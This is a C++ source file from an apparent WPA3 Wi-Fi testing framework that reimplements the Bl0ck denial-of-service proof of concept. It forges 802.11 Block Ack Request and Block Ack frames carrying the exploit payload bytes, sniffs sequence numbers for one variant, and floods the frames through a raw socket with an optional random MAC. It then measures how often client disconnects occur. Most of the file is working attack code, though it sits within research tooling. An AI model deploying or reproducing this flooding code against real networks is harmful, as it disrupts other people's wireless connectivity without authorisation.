#include "attacks/DoS_soft/bl0ck/bl0ck.h"
#include <cassert>
#include <cerrno>
#include <chrono>
#include <condition_variable>
#include <fstream>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <memory>
#include <net/if.h>
#include <nlohmann/json.hpp>
#include <random>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <thread>
#include <unistd.h>
#include "attacks/components/setup_connections.h"
#include "attacks/components/sniffer_helper.h"
#include "config/RunStatus.h"
#include "default.h"
#include "ex_program/external_actors/ExternalConn.h"
#include "ex_program/hostapd/hostapd_helper.h"
#include "logger/error_log.h"
#include "logger/log_util.h"
#include "net_parser/dot11/dot11_defs.h"
#include "net_parser/radiotap_defs.h"
#include "observer/iperf_wrapper.h"
#include "observer/observers.h"
#include "observer/trace_cmd_wrapper.h"
#include "observer/tshark_wrapper.h"
#include "system/hw_capabilities.h"
#include "system/ip.h"
#include "visual/result_helper.h"

// rewrite from python
// https://github.com/efchatz/Bl0ck/tree/main?tab=readme-ov-file
namespace wpa3_tester::bl0ck_attack {
using namespace std;
using namespace filesystem;
using namespace chrono;
using json = nlohmann::json;

static frame_raw_t make_bar_frame_with_ssc(
	const uint8_t subtype, const MacAddr &ap_mac, const MacAddr &sta_mac, const uint16_t ssc) {
	const auto rt = radiotap::make_tx_inject_hdr(radiotap::TX_NOACK | radiotap::TX_ORDER);
	const dot11::BARHdr hdr{
		{ { dot11::make_fc0(dot11::TYPE_CTRL, subtype), 0x00 }, 0, ap_mac, sta_mac }, dot11::BAR_CTRL_COMPRESSED, ssc
	};
	frame_raw_t raw;
	raw.insert(raw.end(), rt.begin(), rt.end());
	const auto *p = reinterpret_cast<const uint8_t *>(&hdr);
	raw.insert(raw.end(), p, p + sizeof(hdr));
	return raw;
}

static frame_raw_t make_bar_or_ba_frame(
	const uint8_t subtype, const MacAddr &ap_mac, const MacAddr &sta_mac, const uint16_t fn, const uint16_t sn) {
	return make_bar_frame_with_ssc(subtype, ap_mac, sta_mac, dot11::make_seq_ctl(sn, fn));
}

// Bl0ck PoC payload from Bl0ck/exploits/BAR_BA.py
static constexpr uint8_t BL0CK_PAYLOAD_FILL = 0xFF;
static constexpr size_t BL0CK_PAYLOAD_FILL_BYTES = 28;
static constexpr array<uint8_t, 4> BL0CK_PAYLOAD_TAIL = { 0x7f, 0x92, 0x08, 0x80 };
static constexpr size_t BL0CK_BA_BITMAP_SIZE = dot11::BLOCK_ACK_BITMAP_SIZE_256; // FN=4 selects 32-octet bitmap

frame_raw_t get_BAR_frame(const MacAddr &ap_mac, const MacAddr &sta_mac, const uint8_t fn, const uint16_t sn) {
	auto raw = make_bar_or_ba_frame(dot11::CTRL_BAR, ap_mac, sta_mac, fn, sn);
	// BAR Information ends after SSC; Bl0ck still appends the same 32 trailing bytes
	raw.insert(raw.end(), BL0CK_PAYLOAD_FILL_BYTES, BL0CK_PAYLOAD_FILL);
	raw.insert(raw.end(), BL0CK_PAYLOAD_TAIL.begin(), BL0CK_PAYLOAD_TAIL.end());
	return raw;
}

frame_raw_t get_BA_frame(const MacAddr &ap_mac, const MacAddr &sta_mac, const uint16_t fn, const uint16_t sn) {
	auto raw = make_bar_or_ba_frame(dot11::CTRL_BA, ap_mac, sta_mac, fn, sn);
	// FN=4 (B2-B1=2, B0=0) selects the 32-octet Block Ack Bitmap
	constexpr size_t fill_bytes = BL0CK_BA_BITMAP_SIZE - BL0CK_PAYLOAD_TAIL.size();
	raw.insert(raw.end(), fill_bytes, BL0CK_PAYLOAD_FILL);
	raw.insert(raw.end(), BL0CK_PAYLOAD_TAIL.begin(), BL0CK_PAYLOAD_TAIL.end());
	return raw;
}

frame_raw_t get_BARS_frame(const MacAddr &ap_mac, const MacAddr &sta_mac, const uint16_t seq_ctl) {
	// BAR_SC.py sends only the 4-byte BAR control (compressed) + exact sniffer SSC, no trailing payload.
	return make_bar_frame_with_ssc(dot11::CTRL_BAR, ap_mac, sta_mac, seq_ctl);
}

struct BARSContext {
	atomic<uint16_t> current_sc{ 0 };
	atomic<bool> has_sc{ false };
	atomic<bool> stop{ false };
};

// dst_mac=STA: sniffs AP->STA QoS frames to get AP's current TX SN (paper BAR_SC.py: wlan dst STA)
static void bars_sniffer_thread(const MacAddr &dst_mac, const string &iface, BARSContext &ctx, const int timeout_sec) {
	const string filter = "wlan type data subtype qos-data and wlan addr1 " + dst_mac.to_string();
	components::poll_sniffer<monostate>(
		nullptr,
		chrono::duration_cast<milliseconds>(seconds(timeout_sec)),
		[&](const frame_raw_t &raw) -> optional<monostate> {
			if(ctx.stop.load()) { return monostate{}; }
			const uint16_t rt_len = radiotap::get_rt_len(raw);
			const auto *qos = dot11::parse_qos_data(raw, rt_len);
			if(!qos) { return nullopt; }
			// keep the exact Sequence Control (SN + FN) from the captured QoS Data frame
			const uint16_t sc = qos->hdr.seq_ctl;
			ctx.current_sc.store(sc);
			ctx.has_sc.store(true);
			log(LogLevel::DEBUG, "Sniffer: Updated SSN={} FN={} (SC=0x{:04x})", qos->seq_num(), qos->frag_num(), sc);
			return nullopt;
		},
		iface,
		filter);
}

void block(const MacAddr &sta_mac, const MacAddr &ap_mac, const string &iface, const int frame_in_batch,
	const string &attack_type, const int duration_sec, const bool is_random, const int ms_interval) {
	assert(attack_type == "BAR" || attack_type == "BA" || attack_type == "BARS");
	log(LogLevel::INFO, "Starting bl0ck exploit - Type: {}", attack_type);
	const RawSocket sock = get_unblocking_socket(iface);
	log(LogLevel::INFO, "Sending frames - Duration: {} sec, Concurrent frames: {}", duration_sec, frame_in_batch);
	const MacAddr sta_hw = is_random ? hw_capabilities::rand_mac() : sta_mac;
	if(is_random) { log(LogLevel::INFO, "Using random transmitter MAC {} for whole attack", sta_hw.to_string()); }
	BARSContext bars_ctx;
	// ReSharper disable once CppTooWideScope // if in BARS/BA if, join after emplace
	optional<jthread> sniffer_thread;
	if(attack_type == "BARS") {
		sniffer_thread.emplace([&] { bars_sniffer_thread(sta_mac, iface, bars_ctx, duration_sec); });
	}
	int iteration = 0;
	const auto end_time = steady_clock::now() + seconds(duration_sec);
	if(attack_type == "BARS") {
		// BAR_SC.py waits until a valid QoS Data frame is observed before sending.
		while(steady_clock::now() < end_time && !bars_ctx.has_sc.load()) { interruptible_sleep(milliseconds(10)); }
		if(!bars_ctx.has_sc.load()) {
			bars_ctx.stop.store(true);
			log(LogLevel::WARNING, "BARS: no AP->STA QoS Data frame captured, not sending forged BAR");
			return;
		}
	}
	while(steady_clock::now() < end_time) {
		frame_raw_t frame;
		if(attack_type == "BAR") {
			frame = get_BAR_frame(ap_mac, sta_hw);
		} else if(attack_type == "BA") {
			frame = get_BA_frame(ap_mac, sta_hw);
		} else {
			frame = get_BARS_frame(ap_mac, sta_hw, bars_ctx.current_sc.load());
		}
		log(LogLevel::DEBUG, "Sending batch {}", iteration);
		for(int i = 0; i < frame_in_batch; ++i) {
			sendto(sock.fd,
				frame.data(),
				frame.size(),
				MSG_DONTWAIT,
				reinterpret_cast<const sockaddr *>(&sock.addr),
				sizeof(sock.addr));
		}
		interruptible_sleep(milliseconds(ms_interval));
		iteration++;
	}
	bars_ctx.stop.store(true);
	log(LogLevel::INFO, "Block attack completed after {} iterations", iteration);
}

// Raw AF_PACKET socket with MSG_DONTWAIT: when the USB TX URB queue is full,
// sendto() returns EAGAIN immediately instead of blocking iface what use synchronous (mt76x2u)
// Frames are dropped but the timing loop runs as designed
RawSocket get_unblocking_socket(const string &iface) {
	const int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
	if(fd < 0) { throw runtime_error(string("bl0ck: socket: ") + strerror(errno)); }
	ifreq ifr{};
	strncpy(ifr.ifr_name, iface.c_str(), IFNAMSIZ - 1);
	if(ioctl(fd, SIOCGIFINDEX, &ifr) < 0) { throw runtime_error(string("bl0ck: ioctl: ") + strerror(errno)); }
	sockaddr_ll addr{};
	addr.sll_family = AF_PACKET;
	addr.sll_protocol = htons(ETH_P_ALL);
	addr.sll_ifindex = ifr.ifr_ifindex;
	if(bind(fd, reinterpret_cast<sockaddr *>(&addr), sizeof(addr)) < 0) {
		throw runtime_error(string("bl0ck: bind: ") + strerror(errno));
	}
	return { fd, addr };
}

static Bl0ckResult compute_result(const RunStatus &rs) {
	Bl0ckResult r{};
	if(rs.get_actor("client")->is_WB()) {
		const auto window = visual::helper::get_run_window(rs, rs.get_actor("client"));
		const auto disc_times = get_time_logs(rs, "client", "CTRL-EVENT-DISCONNECTED", window);
		r.disconnect_count = static_cast<int>(disc_times.size());
		const auto conn_times = get_time_logs(rs, "client", "CTRL-EVENT-CONNECTED", window);
		for(const auto &disc: disc_times) {
			for(const auto &conn: conn_times) {
				if(conn > disc) {
					r.reconnect_times_ms.push_back(
						static_cast<double>(duration_cast<milliseconds>(conn - disc).count()));
					break;
				}
			}
		}
	}
	if(rs.get_actor("ap")->is_WB()) {
		const auto window = visual::helper::get_run_window(rs, rs.get_actor("ap"));
		r.ap_disconnected = !get_time_logs(rs, "ap", "AP-STA-DISCONNECTED", window).empty();
	}
	if(r.disconnect_count > 0 || r.ap_disconnected) { log(LogLevel::INFO, "Client disconnected"); }
	return r;
}

static Bl0ckResult load_result(const RunStatus &rs) {
	const path p = rs.run_folder() / RESULT_NAME;
	ifstream f(p);
	if(!f.is_open()) {
		log(LogLevel::WARNING, "result.json not found, recomputing");
		return compute_result(rs);
	}
	const json j = json::parse(f);
	Bl0ckResult r{};
	r.disconnect_count = j.at("disconnect_count").get<int>();
	if(j.contains("ap_disconnected") && !j.at("ap_disconnected").is_null()) {
		r.ap_disconnected = j.at("ap_disconnected").get<bool>();
	}
	r.reconnect_times_ms = j.value("reconnect_times_ms", vector<double>{});
	return r;
}

void setup_attack(RunStatus &rs) {
	components::client_ap_setup_t(rs);
	if(rs.actor("client2")) {
		components::setup_STA(rs, "client2");
		rs.process_manager.wait_for("client2", "EVENT-CONNECTED", seconds(80)); //FIXME hardcoded timeout
		if(rs.get_actor("client2")[SK::ip_addr]) { ip::set_ip(rs, "client2"); }
	}
	components::setup_rogue_ap(rs, nullopt);
}

void run_bl0ck_attack(RunStatus &rs) {
	const auto &att_cfg = rs.config().at("attack_config");
	const auto &attacker = rs.get_actor("attacker");
	const string iface = attacker.get(SK::iface);
	const string STA_mac = rs.get_actor("client").get(SK::mac);
	const string AP_mac = rs.get_actor("ap").get(SK::mac);
	const string bl0ck_att_type = att_cfg.at("attack_variant");
	const int duration = att_cfg.at("attack_time_sec");
	const int frame_in_batch = att_cfg.at("frame_in_batch");
	const bool random_mac = att_cfg.at("random_MAC");
	const int ms_interval = att_cfg.at("ms_interval");
	rs.start_observers();
	log(LogLevel::INFO, "Block Attack START (Type: {}, Frames: {})", bl0ck_att_type, frame_in_batch);
	interruptible_sleep(seconds(att_cfg.at("sleep_before_sec")));
	rs.process_manager.write_log_all(ATTACK_START_tag);
	block(STA_mac, AP_mac, iface, frame_in_batch, bl0ck_att_type, duration, random_mac, ms_interval);
	rs.process_manager.write_log_all(ATTACK_STOP_tag);
	interruptible_sleep(seconds(att_cfg.at("sleep_after_sec")));
	rs.process_manager.stop_all();
	auto [disconnect_count, ap_disconnected, reconnect_times_ms] = compute_result(rs);
	rs.save_result({ { "disconnect_count", disconnect_count },
		{ "ap_disconnected", ap_disconnected },
		{ "reconnect_times_ms", reconnect_times_ms } });
}

void stats_bl0ck_attack(const RunStatus &rs) {
	log(LogLevel::INFO, "Bl0ck attack stats");
	vector<unique_ptr<GraphElements>> elements;
	rs.log_events(elements, { DISCONNECT, CONNECT, TESTER_TAGS });
	if(rs.actor("rogue_ap")) {
		elements.push_back(make_unique<EventLines>(get_time_logs(rs, "rogue_ap", "Captured a WPA"), "MANA", "black"));
	}
	// BA/BAR are injected by attacker - mt76x2u does not loopback injected frames,
	// so they don't appear in attacker_capture.pcap. Use client sniff_iface instead.
	const string ba_src = rs.actor("client") && rs.get_actor("client")->is_WB() ? "client" : "attacker";
	observer::tshark::pcap_events(rs,
		elements,
		{
			// ----- protected with MFP (action frames)
			{ ba_src, "wlan.fixed.action_code == 0x00", "ADDBA req", "blue" },
			{ ba_src, "wlan.fixed.action_code == 0x01", "ADDBA res", "blue" },
			{ ba_src, "wlan.fixed.action_code == 0x02", "DELBA", "blue" },
			{ ba_src, "(wlan.fc.type_subtype == 0x0018) && (wlan.fixed.ssc.fragment == 4)", "BAR_fn4", "cyan" },
			{ ba_src, "(wlan.fc.type_subtype == 0x0019) && (wlan.fixed.ssc.fragment == 4)", "BA_fn4", "purple" },
		});
	if(auto ampdu = observer::trace_cmd::get_bl0ck_logs(rs, "ap"); !ampdu.empty()) {
		elements.push_back(make_unique<GraphStairs<observer::trace_cmd::AmpduAction>>(
			ampdu, observer::trace_cmd::ampdu_action_labels(), "AMPDU", "purple", YAxis::Y2));
	}
	const path iperf_dir = observer::get_observer_folder(rs, "iperf3");
	if(auto xy = observer::iperf_log_to_xy(iperf_dir / "ap_iperf3_server.log", "AP-RX", "red")) {
		elements.push_back(make_unique<GraphXYPoints>(std::move(*xy)));
	}
	if(auto xy = observer::iperf_log_to_xy(iperf_dir / "client_iperf3_gen.log", "CL-TX", "blue")) {
		elements.push_back(make_unique<GraphXYPoints>(std::move(*xy)));
	}
	//const path attacker_graph = observer::tshark::tshark_graph(rs, "attacker", elements);
	const path client_graph = observer::tshark::tshark_graph(rs, "client", elements);
	const Bl0ckResult result = load_result(rs);
	generate_report(rs, result, /*attacker_graph,*/ client_graph);
	log(LogLevel::INFO, "Bl0ck attack stats done");
}
}
